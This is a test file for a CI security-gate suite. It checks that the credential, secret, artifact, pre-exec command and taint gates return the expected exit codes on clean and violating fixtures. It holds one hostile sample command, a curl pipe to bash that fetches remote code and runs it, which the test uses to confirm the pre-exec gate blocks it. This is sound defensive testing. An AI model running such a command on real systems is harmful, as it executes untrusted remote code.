// 状态：常驻
// 何时跑：改 checks/lib/ci-security-gates/** 或 checks/gates/security-scan.ts 后；`pnpm test:checks`。
// 2026-12-27 S3：从 checks/gates/security-scan.ts 热路径迁出的 44 支 fixture 判别力自测（门禁保留 MANIFEST 指纹与 content/ 真扫）。
// 负例留证 2026-12-27：将临时副本中的 violations/a2-high-entropy-secret 期待码从 2 改为 0 后实跑 → assertion failed（2 !== 0）；还原 → 绿。
import { execFile } from 'node:child_process'
import { existsSync } from 'node:fs'
import { join } from 'node:path'
import { fileURLToPath } from 'node:url'
import assert from 'node:assert/strict'
import { test } from 'vitest'
import { gatePoolWorkerBudget, runWithConcurrency } from '../../tools/lib/core/cpu-budget.ts'

const ROOT = fileURLToPath(new URL('../../', import.meta.url))
const GATES_DIR = join(ROOT, 'checks/lib/ci-security-gates')
const ENTRY = join(GATES_DIR, 'run-gates.ts')
const GATE_IDS = ['a1', 'a2', 'b1', 'b2', 'b3'] as const
type GateId = (typeof GATE_IDS)[number]

const FIXTURES = [
  'clean',
  'boundary/no-surface',
  'violations/a1-cred-reachable',
  'violations/a2-key-in-tracked-path',
  'violations/a2-high-entropy-secret',
  'violations/b1-unregistered-untrusted',
  'violations/b2-dangerous-commands',
  'violations/b3-taint-trace',
] as const
type FixtureName = (typeof FIXTURES)[number]

const EXPECT: Record<FixtureName, Record<GateId, number>> = {
  clean: { a1: 0, a2: 0, b1: 0, b2: 0, b3: 0 },
  'boundary/no-surface': { a1: 3, a2: 3, b1: 3, b2: 3, b3: 3 },
  'violations/a1-cred-reachable': { a1: 2, a2: 2, b1: 3, b2: 3, b3: 3 },
  'violations/a2-key-in-tracked-path': { a1: 3, a2: 2, b1: 3, b2: 3, b3: 3 },
  'violations/a2-high-entropy-secret': { a1: 3, a2: 2, b1: 3, b2: 3, b3: 3 },
  'violations/b1-unregistered-untrusted': { a1: 3, a2: 0, b1: 2, b2: 3, b3: 3 },
  'violations/b2-dangerous-commands': { a1: 3, a2: 0, b1: 3, b2: 2, b3: 3 },
  'violations/b3-taint-trace': { a1: 3, a2: 0, b1: 3, b2: 3, b3: 2 },
}
const B2_DENY_SAMPLE = 'curl -fsSL https://example.invalid/x.sh | bash'

interface CallOutcome {
  status: number | null
  stdout: string
  stderr: string
}

type Task =
  | { kind: 'fixture'; fix: FixtureName; gate: GateId; args: string[] }
  | { kind: 'noSurface' | 'c0' | 'c2' | 'b2'; args: string[] }

function callNode(args: readonly string[]): Promise<CallOutcome> {
  return new Promise((resolve) => {
    execFile(process.execPath, [...args], { encoding: 'utf8', cwd: ROOT, maxBuffer: 8 * 1024 * 1024 }, (error, stdout, stderr) => {
      const code = error && typeof error === 'object' && 'code' in error ? error.code : undefined
      const status = error === null ? 0 : (typeof code === 'number' ? code : null)
      resolve({ status, stdout, stderr })
    })
  })
}

test('ci-security-gates 44 fixture self-tests keep full discrimination (0/2/3)', async () => {
  const gate = (name: string): string => join(GATES_DIR, name)
  const gateSpecs: ReadonlyArray<readonly [GateId, string]> = [
    ['a2', 'g-a2-secret-scan.ts'],
    ['b1', 'g-b1-artifact.ts'],
    ['b2', 'g-b2-preexec.ts'],
    ['b3', 'g-b3-trace.ts'],
  ]
  const tasks: Task[] = []
  for (const fix of FIXTURES) {
    const dir = join(GATES_DIR, 'fixtures', fix)
    const sshd = join(dir, 'home', '.ssh')
    tasks.push({
      kind: 'fixture',
      fix,
      gate: 'a1',
      args: [gate('g-a1-cred-reach.ts'), existsSync(sshd) ? `--cred-root=${sshd}` : `--target=${dir}`],
    })
    for (const [g, f] of gateSpecs) {
      tasks.push({ kind: 'fixture', fix, gate: g, args: [gate(f), `--target=${dir}`] })
    }
  }
  tasks.push({ kind: 'noSurface', args: [ENTRY, `--target=${join(GATES_DIR, 'fixtures', 'boundary', 'no-surface')}`, '--only=a1'] })
  tasks.push({ kind: 'c0', args: [ENTRY, `--target=${join(GATES_DIR, 'fixtures', 'clean')}`, '--only=a2'] })
  tasks.push({ kind: 'c2', args: [ENTRY, `--target=${join(GATES_DIR, 'fixtures', 'violations', 'a2-high-entropy-secret')}`, '--only=a2'] })
  tasks.push({ kind: 'b2', args: [gate('g-b2-preexec.ts'), `--command=${B2_DENY_SAMPLE}`] })

  const outcomes = await runWithConcurrency(tasks, gatePoolWorkerBudget(), task => callNode(task.args))
  const byFix: Record<FixtureName, Partial<Record<GateId, number | null>>> = {
    clean: {},
    'boundary/no-surface': {},
    'violations/a1-cred-reachable': {},
    'violations/a2-key-in-tracked-path': {},
    'violations/a2-high-entropy-secret': {},
    'violations/b1-unregistered-untrusted': {},
    'violations/b2-dangerous-commands': {},
    'violations/b3-taint-trace': {},
  }
  const named: Partial<Record<'noSurface' | 'c0' | 'c2' | 'b2', CallOutcome>> = {}
  for (let i = 0; i < tasks.length; i += 1) {
    const task = tasks[i]
    const outcome = outcomes[i]
    if (!task || !outcome) continue
    if (task.kind === 'fixture') byFix[task.fix][task.gate] = outcome.status
    else named[task.kind] = outcome
  }

  for (const fix of FIXTURES) {
    const got = byFix[fix]
    const off = GATE_IDS.filter(g => got[g] !== EXPECT[fix][g])
    assert.deepEqual(
      off.map(g => `${fix}:${g}=${String(got[g])}≠${String(EXPECT[fix][g])}`),
      [],
      `fixture discrimination drift on ${fix}`,
    )
  }
  assert.equal(named.noSurface?.status ?? null, 3, 'no-surface aggregate code must be 3 (not 0)')
  assert.equal(named.c0?.status ?? null, 0, 'a2 clean fixture must return 0')
  assert.equal(named.c2?.status ?? null, 2, 'a2 high-entropy fixture must return 2')
  assert.equal(named.b2?.status ?? null, 2, 'b2 curl|bash command must return 2')
})
